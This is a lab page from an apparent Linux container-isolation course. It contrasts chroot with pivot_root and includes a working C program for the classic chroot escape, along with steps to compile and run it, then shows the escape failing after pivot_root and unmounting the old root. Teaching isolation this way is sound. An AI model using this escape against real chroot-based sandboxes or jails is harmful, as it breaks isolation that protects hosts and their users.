<a id="pivot-root-vs-chroot"></a>
# The old root has to become unreachable, not just unused

!!! abstract "At a glance"
    **You will learn:** `chroot` leaves the old root reachable, and a process with `CAP_SYS_CHROOT` can walk back out of it. `pivot_root` in a private mount namespace, followed by unmounting the old root, leaves no path to it at all. You'll show the escape working, then show it failing.

    **Before you start:** [`bare`](../../strands/lab-topologies.md#bare) is still up, and you are root. Read [Module 0.4's question](../../phases/00-linux-primitives.md#m0-4) on which of the two calls changes `/` for the whole mount namespace. Answer it from `man 2 pivot_root` before step 5, not after.

## Why this matters

A container's filesystem isolation is only as good as how it got there. `chroot` changes what one process calls `/`. It doesn't touch the mount tree, so the old root is still there to be found. `pivot_root` swaps the root of the whole mount namespace, and once you unmount the old root it has no name at all. That difference is what an attacker probes in [Phase 10](../../phases/10-security.md).

## Setup

Build a minimal root filesystem at `/root/rootfs` with a static binary in it. Fetch the `busybox-static` package and unpack a tree with `/bin/busybox` plus its symlinks, and empty `/proc`, `/sys`, `/dev` and `/oldroot` directories. It needs nothing else, because a static binary needs no loader and no libc.

??? tip "One way to do it on a Debian-family guest"
    ```sh
    cd /tmp && apt-get download busybox-static
    dpkg -x busybox-static_*.deb /tmp/bb
    mkdir -p /root/rootfs/{bin,proc,sys,dev,oldroot}
    cp "$(find /tmp/bb -name busybox -type f)" /root/rootfs/bin/busybox
    chroot /root/rootfs /bin/busybox --install -s /bin
    ```

:white_check_mark: **Expect:** `ls /root/rootfs/bin` shows `busybox` and a list of symlinks to it, such as `sh` and `ls`.

## Steps

### 1. Enter a `chroot`

```sh
chroot /root/rootfs /bin/sh
cat /etc/hostname
```

:white_check_mark: **Expect:** the `cat` fails. You can't name the host's `/etc/hostname` from in here. So far, it looks isolated.

### 2. Escape it

From inside the `chroot`, run the classic escape:

1. Open a directory fd.
2. `chroot` into a subdirectory.
3. `chdir` up, past the new root, many times.
4. `chroot .`

`busybox chroot` can't do this, because it never leaves its working directory outside the new root. Use the short C program below, then read a host file.

??? tip "The escape program"
    Save this as `escape.c` on the guest, in a second shell outside the `chroot`:

    ```c
    #include <unistd.h>
    #include <sys/stat.h>
    int main(void) {
        mkdir("x", 0755); chroot("x");          /* cwd is now outside the root */
        for (int i = 0; i < 64; i++) chdir("..");
        chroot("."); execl("/bin/sh", "sh", (char *)0);
    }
    ```

    Compile it statically into the rootfs, because the rootfs has no compiler and no libc:

    ```sh
    apt install -y gcc libc6-dev
    gcc -static -o /root/rootfs/escape escape.c
    ```

    Then, inside the `chroot`, run `/escape`.

:white_check_mark: **Expect:** you get a shell, and `cat /etc/hostname` now prints the guest's hostname. You are back at the real root.

Type `exit` twice: once for the escaped shell, once for the `chroot`.

### 3. Explain why it worked

Use your reading. `chroot` changes one process's idea of `/`. It doesn't touch the mount tree, and the process's *current directory* can still sit outside the new root.

:white_check_mark: **Expect:** one or two sentences in your notes, in your own words.

### 4. Make a private mount namespace

```sh
unshare --mount --fork bash
mount --make-rprivate /
```

:white_check_mark: **Expect:** a new shell. Nothing you mount or unmount in it propagates back to the host.

**Why:** this step is essential. Without `--make-rprivate`, the unmount in step 6 can propagate to the host and take the host's mounts with it.

### 5. Pivot into the rootfs

`pivot_root` requires the new root to be a mount point, so bind-mount it onto itself first:

```sh
mount --bind /root/rootfs /root/rootfs
cd /root/rootfs && pivot_root . oldroot
ls /
```

:white_check_mark: **Expect:** `/` now shows only the rootfs. The host's root is still reachable at `/oldroot`.

### 6. Remove the old root

```sh
umount -l /oldroot
rmdir /oldroot
ls /oldroot 2>&1
```

:white_check_mark: **Expect:** `No such file or directory`.

### 7. Try the escape again

Run `/escape` again, then look for the host:

```sh
/escape
cat /etc/hostname
mount -t proc proc /proc
cat /proc/self/mountinfo
exit                      # leave the shell /escape started
```

:white_check_mark: **Expect:**

- The program runs, but its walk up with `..` stops at the rootfs's own `/`. `cat /etc/hostname` still fails, because the rootfs has no `/etc`.
- `/proc/self/mountinfo` lists only your rootfs and what you mounted under it. The old root's mounts are simply absent.

**Why:** the old root isn't merely forbidden. It isn't mounted anywhere in this namespace, so it has no name.

## Takeaway

> `chroot` hides the old root from one process. `pivot_root` plus `umount` removes it from the mount namespace, so there is no path left to walk.

## Write down

- [ ] A one-sentence answer to [the checklist claim](../../phases/00-linux-primitives.md#checklist) on why a correct `pivot_root` resists an escape that `chroot` doesn't. Phrase it in terms of the mount namespace, not permissions. You'll need it word for word as an [attacker in Phase 10](../../phases/10-security.md).

??? question "Check yourself"
    You skip `umount -l /oldroot` after `pivot_root`. Does the escape work?

    ??? success "Answer"
        It doesn't need to: the host's root is still mounted at `/oldroot`, so any process in the namespace can just read it. Unmounting is what removes the last path to the old root.

## Clean up

```sh
exit
rmdir /root/rootfs/x 2>/dev/null; rm -f /root/rootfs/escape
findmnt | grep rootfs
```

Exiting the mount namespace destroys every mount you made inside it. That's why step 4 made a new one. `findmnt | grep rootfs` on the host should return nothing. Leave `/root/rootfs` on disk, because [the capstone](20-container-from-scratch.md) uses it. Keep the guest up.
